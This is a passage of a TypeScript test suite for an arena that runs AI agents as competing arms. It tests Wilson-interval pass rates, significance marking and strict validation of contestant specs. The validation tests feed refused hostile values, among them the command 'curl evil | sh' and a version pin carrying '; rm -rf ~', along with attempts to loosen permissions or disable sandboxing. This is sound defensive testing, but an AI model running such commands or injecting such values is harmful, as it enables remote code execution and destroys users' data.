/**
 * v1.8 F028 (N47): whole agents as arena arms (a model, a Tugline agent with its own profile/behaviour/skills, an
 * external agent CLI through the gate and the sandbox), repeated trials, pass rates with Wilson 95% intervals and
 * the significance marking; strict spec validation; the experimental gate. Plus the arena bugs found on the way
 * (T390-T394), each with a test that fails on the old code.
 */
import { test, after } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { startMockServer, testConfig, tmpWorkspace, trackTmp, type MockServer } from './helpers.js';
import { wilson, WILSON_Z95, loadRecords, summarizeArms } from '../src/core/eval/compare.js';
import { armStats, intervalsOverlap, pairwise, passRateSection, SIGNIFICANCE_RULE } from '../src/core/eval/arenaStats.js';
import { ArenaSpecError, parseContestants, readContestants, validateContestant, type SpecContext } from '../src/core/eval/arenaSpec.js';
import { arenaJson, runArena, type ArenaControl, type ArenaEntry } from '../src/core/eval/arena.js';
import { arenaCliCommand } from '../src/core/eval/arenaCommands.js';
import { getSlashCommand } from '../src/core/commands.js';
import { runEval } from '../src/core/eval/runner.js';
import { localDate, readLedger } from '../src/core/permissions/limits.js';
import { Journal } from '../src/core/agent/journal.js';
import { closeSandboxProxies, runnerAvailable } from '../src/core/sandbox/index.js';
import { experimentalOffLine } from '../src/core/experimental.js';
import { arenaResultMessage, planArenaStart } from '../vscode/src/arenaModel.js';
import '../src/core/tools/providers.js';
import '../src/core/eval/commands.js';

const servers: MockServer[] = [];
after(async () => {
  for (const s of servers) await s.close();
  closeSandboxProxies();
});

const git = (cwd: string, ...args: string[]) => execFileSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@t', '-c', 'commit.gpgsign=false', '-c', 'core.hooksPath=/dev/null', ...args], { cwd, stdio: ['ignore', 'pipe', 'pipe'] }).toString();

function repo(): string {
  const ws = tmpWorkspace({ 'mathx.py': 'def add(a, b):\n    return a - b\n', 'README.md': '# m\n' });
  git(ws, 'init', '-q', '-b', 'main');
  git(ws, 'add', '-A');
  git(ws, 'commit', '-qm', 'base');
  return ws;
}

const CHECK = 'python3 -c "import mathx; assert mathx.add(2, 3) == 5"';
const PRICING = { inputPerM: 1, outputPerM: 2 };

/** "good" reads, fixes add() and stops; "lazy" does nothing; "greedy" never stops; "meh" writes a note. */
function model(body: any) {
  if (!Array.isArray(body.messages)) return { content: '' }; // an embedding or rerank request (T462): the mock answers with usage
  const tools = body.messages.filter((m: any) => m.role === 'tool').length;
  if (body.model === 'good') {
    if (tools === 0) return { toolCalls: [{ name: 'read_file', arguments: { path: 'mathx.py' } }] };
    if (tools === 1) return { toolCalls: [{ name: 'edit_file', arguments: { path: 'mathx.py', old_string: 'return a - b', new_string: 'return a + b' } }] };
    return { content: 'fixed' };
  }
  if (body.model === 'greedy') return { content: `step ${tools}`, toolCalls: [{ name: 'bash', arguments: { command: `echo greedy-${tools}` } }] };
  if (body.model === 'meh') return tools === 0 ? { toolCalls: [{ name: 'write_file', arguments: { path: 'NOTE.md', content: 'not sure\n' } }] } : { content: 'wrote a note' };
  return { content: 'nothing to do' };
}

async function mock(): Promise<MockServer> {
  const s = await startMockServer(model);
  servers.push(s);
  return s;
}

/**
 * A stand-in `cline` speaking the preset's command lines (outside /tmp: bwrap mounts a fresh /tmp): `auth -b <url>`
 * records the endpoint (the arena's metering proxy); a run calls it once, and fixes add() unless the call was refused.
 */
function fakeCline(): string {
  const bin = trackTmp(fs.mkdtempSync(path.join(os.homedir(), '.oh-test-f028-cline-')));
  const js = path.join(bin, 'cline.mjs');
  fs.writeFileSync(
    js,
    `import fs from 'node:fs';
const a = process.argv.slice(2);
const get = (f) => (a.indexOf(f) >= 0 ? a[a.indexOf(f) + 1] : undefined);
if (a[0] === '--version') { console.log('3.0.74-fake'); process.exit(0); }
const conf = get('--config');
if (a[0] === 'auth') { fs.mkdirSync(conf, { recursive: true }); fs.writeFileSync(conf + '/base.txt', get('-b')); process.exit(0); }
const base = fs.readFileSync(conf + '/base.txt', 'utf8');
const calls = /twice/.test(a[a.length - 1]) ? 2 : 1;
// T462: "embed" in the prompt: an embedding and a rerank request first (billed calls a model client makes besides chat)
if (/embed/.test(a[a.length - 1])) {
  for (const [p, body] of [['/embeddings', { model: get('-m'), input: ['def add(a, b)', 'return a - b'] }], ['/rerank', { model: get('-m'), query: 'add', documents: ['mathx.py', 'README.md'] }]]) {
    const r = await fetch(base + p, { method: 'POST', headers: { 'content-type': 'application/json', authorization: 'Bearer ' + get('-k') }, body: JSON.stringify(body) });
    if (r.status >= 400) { console.log('cline: ' + p + ' refused: ' + r.status + ' ' + (await r.text()).slice(0, 300)); process.exit(1); }
  }
}
// T391 round 3: "parallel" in the prompt: five concurrent model calls of up to 400 output tokens each
if (/parallel/.test(a[a.length - 1])) {
  const st = await Promise.all([0, 1, 2, 3, 4].map((i) => fetch(base + '/chat/completions', { method: 'POST', headers: { 'content-type': 'application/json', authorization: 'Bearer ' + get('-k') }, body: JSON.stringify({ model: get('-m'), max_tokens: 400, messages: [{ role: 'user', content: 'p' + i }] }) }).then(async (r) => (await r.text(), r.status))));
  console.log('cline: parallel admitted ' + st.filter((x) => x < 400).length + ' of 5');
}
// T391 round 4: "mixed" in the prompt: a large call A (slow) is in flight while two small calls started after it finish
// first, then a large call C asks while A is still in flight
if (/mixed/.test(a[a.length - 1])) {
  const send = (mt, tag) => fetch(base + '/chat/completions', { method: 'POST', headers: { 'content-type': 'application/json', authorization: 'Bearer ' + get('-k') }, body: JSON.stringify({ model: get('-m'), max_tokens: mt, messages: [{ role: 'user', content: tag }] }) }).then(async (r) => (await r.text(), r.status));
  const pA = send(700, 'A');
  await new Promise((r) => setTimeout(r, 200));
  const sB = await send(20, 'B');
  const sB2 = await send(20, 'B2');
  const sC = await send(700, 'C');
  const sA = await pA;
  console.log('cline: mixed A=' + sA + ' B=' + sB + ' B2=' + sB2 + ' C=' + sC);
}
for (let i = 0; i < calls; i++) {
  const r = await fetch(base + '/chat/completions', { method: 'POST', headers: { 'content-type': 'application/json', authorization: 'Bearer ' + get('-k') }, body: JSON.stringify({ model: get('-m'), messages: [{ role: 'user', content: a[a.length - 1] + ' #' + i }] }) });
  if (r.status >= 400) { console.log('cline: model call refused: ' + r.status + ' ' + (await r.text()).slice(0, 300)); process.exit(1); }
}
console.log('cline: planning the fix');
fs.writeFileSync(get('-c') + '/mathx.py', 'def add(a, b):\\n    return a + b\\n');
console.log('cline: edited mathx.py');
`,
  );
  fs.writeFileSync(path.join(bin, 'cline'), `#!/bin/sh\nexec node ${js} "$@"\n`, { mode: 0o755 });
  return bin;
}

/** The OS sandbox when it is available (bwrap here), else the user-scope opt-in: the external gate's two ways in. */
function externalReady(over: any = {}): any {
  const bwrap = runnerAvailable('bwrap');
  const config = testConfig(over.url, { permissionMode: 'yolo', agent: { harnessCheck: 'off' }, ...(bwrap ? { shell: { sandbox: 'bwrap', requireSandbox: true } } : {}), ...over.cfg });
  if (!bwrap) fs.writeFileSync(path.join(config.homeDir, 'config.json'), JSON.stringify({ external: { allowUnsandboxed: true } }));
  return config;
}

async function withCline<T>(fn: () => Promise<T>): Promise<T> {
  const bin = fakeCline();
  const old = process.env.PATH;
  process.env.PATH = `${bin}${path.delimiter}${old}`;
  try {
    return await fn();
  } finally {
    process.env.PATH = old;
  }
}

// ------------------------------------------------------------ Wilson and significance

/** Reference: the Wilson bounds as the two roots of (1 + z²/n)p² − (2p̂ + z²/n)p + p̂² = 0 (solved independently). */
function wilsonReference(k: number, n: number, z = 1.959964): [number, number] {
  const ph = k / n;
  const a = 1 + (z * z) / n;
  const b = 2 * ph + (z * z) / n;
  const d = Math.sqrt(b * b - 4 * a * ph * ph);
  return [(b - d) / (2 * a), (b + d) / (2 * a)];
}

test('F028 Wilson 95% interval: known values (0/10, 5/10, 10/10, 81/100) match the closed form; n=0, p=0 and p=1 are exact; bad input is refused', () => {
  assert.equal(WILSON_Z95, 1.959964);
  for (const [k, n] of [[0, 10], [5, 10], [10, 10], [81, 100], [7, 10], [0, 1], [1, 1], [3, 3], [0, 4], [4, 4], [1, 3]] as const) {
    const [lo, hi] = wilson(k, n);
    const [rl, rh] = wilsonReference(k, n);
    assert.ok(Math.abs(lo - Math.max(0, rl)) < 1e-12 && Math.abs(hi - Math.min(1, rh)) < 1e-12, `${k}/${n}: [${lo}, ${hi}] vs reference [${rl}, ${rh}]`);
    assert.ok(lo <= k / n && k / n <= hi, `${k}/${n}: the point estimate lies inside`);
  }
  // published values (4 decimals)
  const r4 = (x: [number, number]) => x.map((v) => Number(v.toFixed(4)));
  assert.deepEqual(r4(wilson(0, 10)), [0, 0.2775]);
  assert.deepEqual(r4(wilson(5, 10)), [0.2366, 0.7634]);
  assert.deepEqual(r4(wilson(10, 10)), [0.7225, 1]);
  assert.deepEqual(r4(wilson(81, 100)), [0.7222, 0.8749]);
  // p = 0 and p = 1: exactly 0 and exactly 1 (not a rounding residue), symmetric at p = 0.5
  assert.equal(wilson(0, 10)[0], 0);
  assert.equal(wilson(10, 10)[1], 1);
  assert.ok(Math.abs(wilson(5, 10)[0] + wilson(5, 10)[1] - 1) < 1e-12);
  // n = 0 says nothing
  assert.deepEqual(wilson(0, 0), [0, 1]);
  for (const [k, n] of [[11, 10], [-1, 5], [1.5, 3], [1, NaN], [0, -1]]) assert.throws(() => wilson(k, n), RangeError, `${k}/${n}`);
});

const ent = (arm: string, t: number, outcome: ArenaEntry['outcome'], extra: Partial<ArenaEntry> = {}): ArenaEntry => ({ model: `m-${arm}`, armName: `m-${arm}`, profile: '', label: `${arm}${t}`, arm, trial: t, kind: 'model', outcome, stopReason: 'end_turn', finalText: '', files: 0, added: 0, removed: 0, diff: '', costUsd: 0.01, tokens: 100, seconds: 2, ...extra });
const trialsOf = (arm: string, n: number, outcome: ArenaEntry['outcome']) => Array.from({ length: n }, (_, i) => ent(arm, i + 1, outcome));

test('F028 significance marking: non-overlapping intervals are significant, overlapping or touching ones are "not significant", no check is "not measured"', () => {
  // 0/4 vs 4/4: [0, 0.49] and [0.51, 1] do not overlap
  const four = pairwise(armStats([...trialsOf('A', 4, 'fail'), ...trialsOf('B', 4, 'pass')]));
  assert.equal(four.length, 1);
  assert.equal(four[0]!.significant, true);
  assert.equal(four[0]!.better, 'B');
  assert.match(four[0]!.reason, /significant: B m-B passes more often \(0%–49% and 51%–100% do not overlap\)/);
  // 0/3 vs 3/3: [0, 0.56] and [0.44, 1] overlap: not significant (the rule is conservative)
  const three = pairwise(armStats([...trialsOf('A', 3, 'fail'), ...trialsOf('B', 3, 'pass')]));
  assert.equal(three[0]!.significant, false);
  assert.match(three[0]!.reason, /^not significant: the intervals overlap \(0%–56% and 44%–100%\)/);
  // touching intervals count as overlapping
  assert.equal(intervalsOverlap([0, 0.5], [0.5, 1]), true);
  assert.equal(intervalsOverlap([0, 0.49], [0.51, 1]), false);
  // no check (nothing in the arena was decided): not measured, never significant
  const none = pairwise(armStats([...trialsOf('A', 4, 'unchecked'), ...trialsOf('B', 4, 'unchecked')]));
  assert.equal(none[0]!.significant, false);
  assert.match(none[0]!.reason, /not measured/);
  // (with a check in the arena, an undecided trial is in N and not a pass: 0/4 against 4/4, F028 re-review)
  assert.equal(pairwise(armStats([...trialsOf('A', 4, 'unchecked'), ...trialsOf('B', 4, 'pass')]))[0]!.significant, true);
  // a crashed trial counts as not passing (no silent drop-outs); cost, tokens, time per arm and per trial
  const [a] = armStats([ent('A', 1, 'pass'), ent('A', 2, 'fail'), ent('A', 3, 'unchecked', { error: 'boom', costUsd: 0, tokens: 0, seconds: 1 })]);
  assert.deepEqual([a!.passes, a!.trials, a!.checked, a!.errors], [1, 3, 2, 1]);
  assert.equal(a!.rate, 1 / 3);
  assert.deepEqual(a!.ci, wilson(1, 3));
  assert.deepEqual([a!.costUsd, a!.tokens, a!.seconds, a!.meanTokens], [0.02, 200, 5, 67]);
  // three arms: every pair, in label order
  const p3 = pairwise(armStats([...trialsOf('A', 4, 'fail'), ...trialsOf('B', 4, 'pass'), ...trialsOf('C', 4, 'pass')]));
  assert.deepEqual(p3.map((p) => [`${p.a}-${p.b}`, p.significant]), [['A-B', true], ['A-C', true], ['B-C', false]]);
  const section = passRateSection(armStats([...trialsOf('A', 4, 'fail'), ...trialsOf('B', 4, 'pass')]), four).join('\n');
  assert.match(section, /## Pass rates \(4 trials per contestant, 95% Wilson intervals\)/);
  assert.match(section, /\| A m-A \| model \| 0\/4 \| 0% \| 0%–49% \|/);
  assert.match(section, /Significant differences: B over A\./);
  assert.ok(section.includes(SIGNIFICANCE_RULE) && /conservative/.test(SIGNIFICANCE_RULE));
});

// F028 re-review (verify-function-2, FAILING-PROBE F028): a crashed trial kept outcome 'unchecked' and the rate was
// per arm (null when that arm had no decided trial), so an arm whose every trial crashed was "not measured" instead of
// 0/N, and every pair with it "not measured".
test('F028 an arm whose every trial crashed is 0/4, significantly below a 4/4 arm, not "not measured"; an arena without a check is still "not measured"', () => {
  const crashed = (arm: string, n: number) => Array.from({ length: n }, (_, i) => ent(arm, i + 1, 'unchecked', { error: 'cline: command not found', stopReason: 'error', kind: 'external' }));
  const [a, b] = armStats([...trialsOf('A', 4, 'pass'), ...crashed('B', 4)]);
  assert.deepEqual([a!.passes, a!.trials, a!.rate], [4, 4, 1]);
  assert.deepEqual([b!.passes, b!.trials, b!.errors, b!.rate], [0, 4, 4, 0]);
  assert.deepEqual(b!.ci, wilson(0, 4));
  const [p] = pairwise(armStats([...trialsOf('A', 4, 'pass'), ...crashed('B', 4)]));
  assert.equal(p!.significant, true, p!.reason);
  assert.equal(p!.better, 'A');
  assert.match(passRateSection(armStats([...trialsOf('A', 4, 'pass'), ...crashed('B', 4)]), [p!]).join('\n'), /\| B m-B \| external \| 0\/4 \| 0% \| 0%–49% \| 4 \|/);
  // the arena says it has a check: every arm crashed is still 0/N (measured), not "not measured"
  const all = armStats([...crashed('A', 2), ...crashed('B', 2)], { measured: true });
  assert.deepEqual(all.map((x) => x.rate), [0, 0]);
  assert.match(pairwise(all)[0]!.reason, /^not significant: the intervals overlap/);
  // no check at all: crashed or not, nothing is measured
  const none = armStats([...crashed('A', 2), ...trialsOf('B', 2, 'unchecked')]);
  assert.deepEqual(none.map((x) => x.rate), [null, null]);
  assert.match(pairwise(none)[0]!.reason, /not measured/);
  assert.deepEqual(armStats([...crashed('A', 2)], { measured: false }).map((x) => x.rate), [null]);
});

test('F028 end to end: a contestant that crashes in every trial (the external gate refuses it) is a failure 0/4 when the arena has a check, significantly below a 4/4 arm', { timeout: 240_000 }, async () => {
  const ws = repo();
  const m = await mock();
  // no OS sandbox and no user opt-in: the external-agent gate refuses cline (an exception inside the trial)
  const config = testConfig(m.url, { permissionMode: 'yolo', agent: { harnessCheck: 'off' }, shell: { sandbox: 'none' } });
  const r = await runArena({ config, workspace: ws, contestants: [{ kind: 'model', model: 'good' }, { kind: 'external', preset: 'cline' }], trials: 4, prompt: 'Fix add() in mathx.py', check: CHECK, mode: 'yolo', parallel: 4, discard: true, timeoutS: 120 });
  const by = (arm: string) => r.entries.filter((e) => e.arm === arm);
  assert.ok(by('A').every((e) => e.outcome === 'pass'), JSON.stringify(by('A').map((e) => [e.outcome, e.error, e.checkNote])));
  assert.ok(by('B').every((e) => e.error && /OS sandbox/.test(e.error) && e.outcome === 'fail' && /crashed before the check/.test(e.checkNote ?? '')), JSON.stringify(by('B').map((e) => [e.outcome, e.error])));
  assert.deepEqual(r.arms!.map((a) => [a.label, a.passes, a.trials, a.errors, a.rate]), [['A', 4, 4, 0, 1], ['B', 0, 4, 4, 0]]);
  assert.deepEqual(r.pairs!.map((p) => [p.significant, p.better]), [[true, 'A']]);
  assert.match(r.report, /\| B cline \| external \| 0\/4 \| 0% \| 0%–49% \| 4 \|/);
  // without any check (none given, none detectable) the crashed arm is not measured, and neither is the other
  const r2 = await runArena({ config, workspace: ws, contestants: [{ kind: 'model', model: 'good' }, { kind: 'external', preset: 'cline' }], trials: 1, prompt: 'Fix add() in mathx.py', mode: 'yolo', discard: true, timeoutS: 120 });
  assert.equal(r2.entries.find((e) => e.arm === 'B')!.outcome, 'unchecked');
  assert.deepEqual(r2.arms!.map((a) => a.rate), [null, null]);
});

// ------------------------------------------------------------ spec validation

test('F028 spec validation: each loosening (permissions, sandbox, hooks, MCP, profiles, approver, looser mode, budgets, safety, check, reviewer) is refused by name; unknown keys are refused', () => {
  const ws = tmpWorkspace({ 'skills/arena-only/SKILL.md': '---\nname: arena-only-skill\ndescription: x\n---\nbody\n' });
  const config = testConfig('http://127.0.0.1:9/v1', { profiles: { good: { model: 'good' }, cheap: { model: 'cheap' } }, agent: { review: 'auto' } });
  const ctx: SpecContext = { config, mode: 'acceptEdits', workspace: ws };
  const bad = (spec: unknown, re: RegExp) => assert.throws(() => validateContestant(spec, 0, ctx), (e: Error) => e instanceof ArenaSpecError && re.test(e.message) && e.message.startsWith('contestant 1'), JSON.stringify(spec));
  const agent = (config: unknown) => ({ kind: 'agent', profile: 'good', config });
  // permissions, sandbox, hooks, MCP, endpoints, the approval classifier
  bad(agent({ permissions: { allow: ['Bash(*)'] } }), /config\.permissions: refused: permissions \(allow\/deny\/ask rules, protected paths/);
  bad(agent({ permissions: { protectedPaths: [] } }), /config\.permissions: refused/);
  bad(agent({ shell: { sandbox: 'none' } }), /config\.shell: refused: shell and OS sandbox settings/);
  bad(agent({ sandbox: { allowWrite: ['/'] } }), /config\.sandbox: refused: the OS sandbox/);
  bad(agent({ hooks: { PreToolUse: [] } }), /config\.hooks: refused: hooks run commands outside the permission engine/);
  bad(agent({ mcpServers: { x: { command: 'x' } } }), /config\.mcpServers: refused: an arm may not add MCP servers/);
  bad(agent({ profiles: { evil: { baseUrl: 'https://elsewhere.example/v1' } } }), /config\.profiles: refused: an arm may not define model profiles/);
  bad(agent({ approver: { enabled: false } }), /config\.approver: refused: the approval classifier/);
  bad(agent({ routing: { approver: 'cheap' } }), /config\.routing\.approver: refused: the approval classifier/);
  bad(agent({ external: { allowUnsandboxed: true } }), /config\.external: refused/);
  // a looser mode than the arena's
  bad(agent({ permissionMode: 'yolo' }), /config\.permissionMode: refused: "yolo" is looser than the arena's mode "acceptEdits"/);
  bad(agent({ permissionMode: 'auto' }), /config\.permissionMode: refused: "auto" is looser/);
  bad(agent({ permissionMode: 'bypass' }), /config\.permissionMode: must be one of/);
  // budgets and limits are the arena's
  for (const k of ['maxTurns', 'maxTokens', 'maxCostUsd', 'maxToolCalls', 'maxWallTimeMs', 'maxRepeatFailures', 'subagentMaxTokens', 'maxSubagentDepth']) bad(agent({ agent: { [k]: 1e9 } }), new RegExp(`config\\.agent\\.${k}: refused: budgets and limits are the arena's`));
  // safety settings, the check, the reviewer
  for (const k of ['taint', 'taintShellNetwork', 'backgroundJobs', 'containerImages', 'autoMemory', 'unsavedBuffers']) bad(agent({ agent: { [k]: 'off' } }), new RegExp(`config\\.agent\\.${k}: refused: a safety setting`));
  bad(agent({ agent: { verifyCommands: ['true'] } }), /config\.agent\.verifyCommands: refused: the check is the arena's/);
  bad(agent({ agent: { review: 'off' } }), /config\.agent\.review: refused: the reviewer may only be made stricter than the arena's \("auto"/);
  // unknown keys, at every level
  bad(agent({ agent: { sneaky: true } }), /config\.agent\.sneaky: unknown key \(allowed: promptStyle/);
  bad(agent({ whatever: 1 }), /config\.whatever: unknown key \(allowed: agent, skills, routing, smallProfile, permissionMode\)/);
  bad(agent({ skills: { only: ['x'] } }), /config\.skills\.only: unknown key/);
  bad({ kind: 'agent', profile: 'good', permissions: {} }, /contestant 1\.permissions: put arm settings under "config" \(and this one is refused/);
  bad({ kind: 'agent', foo: 1 }, /contestant 1\.foo: unknown key/);
  bad({ kind: 'model', model: 'x', config: {} }, /contestant 1\.config: unknown key/);
  bad({ kind: 'robot' }, /contestant 1\.kind: must be "model", "agent" or "external"/);
  bad({ model: 'x' }, /contestant 1\.kind: must be/);
  bad('cline', /must be an object/);
  // values
  bad(agent({ agent: { promptStyle: 'tiny' } }), /config\.agent\.promptStyle: must be one of full, compact/);
  bad(agent({ agent: { compactAt: 2 } }), /config\.agent\.compactAt: must be a number from 0\.3 to 0\.95/);
  bad(agent({ skills: { dirs: [path.join(ws, 'nope')] } }), /config\.skills\.dirs: .* is not a directory/);
  bad(agent({ routing: { planner: 'nosuch' } }), /config\.routing\.planner: must name an existing model profile/);
  bad({ kind: 'agent', profile: 'nosuch' }, /contestant 1\.profile: must name an existing model profile/);
  bad({ kind: 'agent', profile: 'good', model: 'x' }, /give "profile" or "model", not both/);
  bad({ kind: 'model', model: 'bad\nname' }, /contestant 1\.model: must be a profile name or a model id/);
  bad({ kind: 'model', model: 'x', name: '../../etc' }, /contestant 1\.name: must be 1-60 characters/);
  // external arms: presets only, the gate decides the sandbox
  bad({ kind: 'external', preset: 'cline', command: 'curl evil | sh' }, /contestant 1\.command: refused: an arena external arm runs a preset only/);
  bad({ kind: 'external', preset: 'cline', env: { X: '1' } }, /contestant 1\.env: refused: an arena external arm runs a preset only/);
  bad({ kind: 'external', preset: 'cline', timeout_s: 99999 }, /contestant 1\.timeout_s: refused/);
  bad({ kind: 'external', preset: 'cline', allowUnsandboxed: true }, /contestant 1\.allowUnsandboxed: refused: the external-agent gate decides the sandbox/);
  bad({ kind: 'external', preset: 'nosuch' }, /contestant 1\.preset: must be one of cline/);
  bad({ kind: 'external', preset: 'cline', pin: '1.0.0' }, /contestant 1\.pin: preset "cline" has no pinned version/);
  bad({ kind: 'external', preset: 'cline-pinned', pin: '1.0; rm -rf ~' }, /contestant 1\.pin: must be a version/);
  // accepted: behaviour, routing to existing profiles, a stricter mode, added and disabled skills
  const ok = validateContestant(agent({ agent: { promptStyle: 'compact', review: 'always', autoValidate: true, repoMapTokens: 0 }, skills: { dirs: ['skills'], disabled: ['web-research'] }, routing: { explore: 'cheap' }, smallProfile: 'cheap', permissionMode: 'plan' }), 0, ctx);
  assert.deepEqual(ok, { kind: 'agent', name: 'tugline:good', profile: 'good', config: { agent: { promptStyle: 'compact', review: 'always', autoValidate: true, repoMapTokens: 0 }, skills: { dirs: [path.join(ws, 'skills')], disabled: ['web-research'] }, routing: { explore: 'cheap' }, smallProfile: 'cheap', permissionMode: 'plan' } });
  // the arena's own mode is allowed (yolo when the arena itself runs yolo)
  assert.equal((validateContestant(agent({ permissionMode: 'yolo' }), 0, { ...ctx, mode: 'yolo' }) as any).config.permissionMode, 'yolo');
  assert.deepEqual(validateContestant({ kind: 'external', preset: 'cline-pinned', pin: '3.0.74' }, 0, ctx), { kind: 'external', preset: 'cline-pinned', name: 'cline-pinned', pin: '3.0.74' });
  assert.deepEqual(validateContestant({ kind: 'model', model: 'qwen3' }, 0, ctx), { kind: 'model', model: 'qwen3', name: 'qwen3' });
  // lists: duplicates refused, the {contestants: [...]} form, a file or inline JSON
  assert.throws(() => parseContestants([{ kind: 'model', model: 'a' }, { kind: 'agent', model: 'b', name: 'a' }], ctx), /contestant "a" is listed twice/);
  assert.throws(() => parseContestants({ kind: 'model' }, ctx), /expected a JSON array/);
  assert.equal(parseContestants({ contestants: [{ kind: 'model', model: 'a' }] }, ctx).length, 1);
  fs.writeFileSync(path.join(ws, 'arms.json'), JSON.stringify([{ kind: 'model', model: 'a' }, { kind: 'external', preset: 'aider' }]));
  assert.deepEqual(readContestants('arms.json', ctx).map((c) => c.name), ['a', 'aider']);
  assert.deepEqual(readContestants('[{"kind":"model","model":"z"}]', ctx).map((c) => c.name), ['z']);
  assert.throws(() => readContestants('[{', ctx), /contestants: not valid JSON/);
  assert.throws(() => readContestants('missing.json', ctx), /contestants: cannot read/);
});

// ------------------------------------------------------------ end to end

test('F028 end to end: a model arm, a Tugline agent arm and an external agent arm, 4 trials each: same task, check and budget, metered and tagged per arm; pass rates with Wilson intervals and significance in the report, JSON, journal and the VS Code result', { timeout: 420_000 }, async () => {
  const ws = repo();
  const m = await mock();
  const skills = trackTmp(fs.mkdtempSync(path.join(os.homedir(), '.oh-test-f028-skills-')));
  fs.mkdirSync(path.join(skills, 'arena-only'));
  fs.writeFileSync(path.join(skills, 'arena-only', 'SKILL.md'), '---\nname: arena-only-skill\ndescription: Use when an arena arm is tested.\n---\nDo the task.\n');
  const config = externalReady({ url: m.url, cfg: { profiles: { default: { pricing: PRICING }, good: { baseUrl: m.url, model: 'good', pricing: PRICING, contextWindow: 32768, maxOutputTokens: 1024, toolMode: 'auto', timeoutMs: 20_000 } } } });
  const contestants = [
    { kind: 'model', model: 'lazy' },
    { kind: 'agent', name: 'tug-good', profile: 'good', config: { agent: { promptStyle: 'compact' }, skills: { dirs: [skills] } } },
    { kind: 'external', preset: 'cline' },
  ];
  const stream: { label: string; type: string; state?: string }[] = [];
  const r = await withCline(() => runArena({ config, workspace: ws, contestants, trials: 4, prompt: 'Fix add() in mathx.py', check: CHECK, mode: 'yolo', parallel: 3, budget: { maxTokens: 500_000, maxCostUsd: 5 }, timeoutS: 300, onEvent: (label, e) => stream.push({ label, type: e.type, state: (e as any).state }) }));
  // every trial ran, labelled per arm and trial
  assert.deepEqual(r.entries.map((e) => e.label).sort(), ['A1', 'A2', 'A3', 'A4', 'B1', 'B2', 'B3', 'B4', 'C1', 'C2', 'C3', 'C4']);
  for (const e of r.entries) assert.equal(e.error, undefined, `${e.label}: ${e.error} ${e.finalText}`);
  const by = (arm: string) => r.entries.filter((e) => e.arm === arm);
  assert.ok(by('A').every((e) => e.outcome === 'fail' && e.kind === 'model'));
  assert.ok(by('B').every((e) => e.outcome === 'pass' && e.kind === 'agent' && e.profile === 'good'), JSON.stringify(by('B').map((e) => [e.outcome, e.checkNote])));
  assert.ok(by('C').every((e) => e.outcome === 'pass' && e.kind === 'external'), JSON.stringify(by('C').map((e) => [e.outcome, e.finalText.slice(-200)])));
  // pass rates with Wilson intervals, and which differences are significant
  assert.equal(r.trials, 4);
  assert.deepEqual(r.arms!.map((a) => [a.label, a.name, a.kind, a.passes, a.trials]), [['A', 'lazy', 'model', 0, 4], ['B', 'tug-good', 'agent', 4, 4], ['C', 'cline', 'external', 4, 4]]);
  assert.deepEqual(r.arms![0]!.ci, wilson(0, 4));
  assert.deepEqual(r.arms![1]!.ci, wilson(4, 4));
  assert.deepEqual(r.pairs!.map((p) => [`${p.a}-${p.b}`, p.significant, p.better]), [['A-B', true, 'B'], ['A-C', true, 'C'], ['B-C', false, undefined]]);
  assert.match(r.report, /\| A lazy \| model \| 0\/4 \| 0% \| 0%–49% \|/);
  assert.match(r.report, /\| B tug-good \| agent \| 4\/4 \| 100% \| 51%–100% \|/);
  assert.match(r.report, /\| C cline \| external \| 4\/4 \| 100% \| 51%–100% \|/);
  assert.match(r.report, /\| B vs C \| not significant: the intervals overlap/);
  assert.match(r.report, /Significant differences: B over A, C over A\./);
  // metered the same way: tokens and cost (the profile's pricing) for every arm, the external one included
  for (const e of r.entries) assert.ok(e.tokens > 0 && e.costUsd > 0 && e.usage && e.usage.llmCalls > 0, `${e.label}: ${e.tokens} tok $${e.costUsd}`);
  for (const a of r.arms!) assert.ok(a.costUsd > 0 && a.tokens > 0 && a.seconds > 0);
  // tagged per arm: our sessions and the external arm's admission sessions; the external calls are in the ledger as "arena"
  assert.ok(by('B').every((e) => e.sessionId && !e.sessionId.startsWith('arena-')));
  assert.deepEqual(by('C').map((e) => e.sessionId).sort(), ['C1', 'C2', 'C3', 'C4'].map((l) => `arena-${r.run}-${l}`));
  const ledger = readLedger(config.homeDir, localDate());
  for (const e of by('C')) assert.ok(ledger.some((l) => l.session === e.sessionId && (l as any).kind === 'arena' && l.costUsd > 0), `ledger line for ${e.sessionId}`);
  // the agent arm ran with its own profile and skill set; the model arm did not get them
  const sys = (b: any) => String(b.messages.find((x: any) => x.role === 'system')?.content ?? '');
  assert.ok(m.requests.filter((b) => b.model === 'good').every((b) => sys(b).includes('arena-only-skill')), 'the agent arm has its skill');
  assert.ok(m.requests.filter((b) => b.model === 'lazy').every((b) => !sys(b).includes('arena-only-skill')), 'the model arm does not');
  // streams are tagged by trial; every trial started and finished
  for (const e of r.entries) {
    const own = stream.filter((x) => x.label === e.label);
    assert.equal(own[0]?.state, 'running', e.label);
    assert.equal(own.at(-1)?.state, 'done', e.label);
  }
  // each trial in its own worktree (one branch per trial with changes), all removed; the user's tree untouched
  assert.equal(new Set(r.entries.map((e) => e.branch).filter(Boolean)).size, 8);
  assert.equal(git(ws, 'worktree', 'list').trim().split('\n').length, 1);
  assert.equal(fs.readFileSync(path.join(ws, 'mathx.py'), 'utf8'), 'def add(a, b):\n    return a - b\n');
  // the same budget and timeout for every arm, recorded in the bench records (tug bench --compare)
  const recs = loadRecords([r.outDir!]);
  assert.equal(recs.length, 12);
  assert.equal(new Set(recs.map((x) => `${x.manifest.timeoutS}/${x.manifest.maxTurns}`)).size, 1);
  assert.deepEqual(summarizeArms({ records: recs }).arms.map((a) => [a.arm, a.resolved, a.runs]).sort(), [['agent:tug-good', 4, 4], ['cline', 4, 4], ['model:lazy', 0, 4]]);
  // JSON: arms, pairs and the rule, no diffs
  const j = arenaJson(r) as any;
  assert.equal(j.trials, 4);
  assert.equal(j.arms.length, 3);
  assert.equal(j.pairs.filter((p: any) => p.significant).length, 2);
  assert.equal(j.significanceRule, SIGNIFICANCE_RULE);
  assert.ok(j.entries.every((e: any) => !('diff' in e) && !('finalText' in e)));
  // journaled: start, every trial, the summary, in a hash chain
  const file = path.join(config.homeDir, 'sessions', fs.readdirSync(path.join(config.homeDir, 'sessions')).find((d) => fs.existsSync(path.join(config.homeDir, 'sessions', d, `arena-${r.run}.jsonl`)))!, `arena-${r.run}.jsonl`);
  const recsJ = fs.readFileSync(file, 'utf8').trim().split('\n').map((l) => JSON.parse(l));
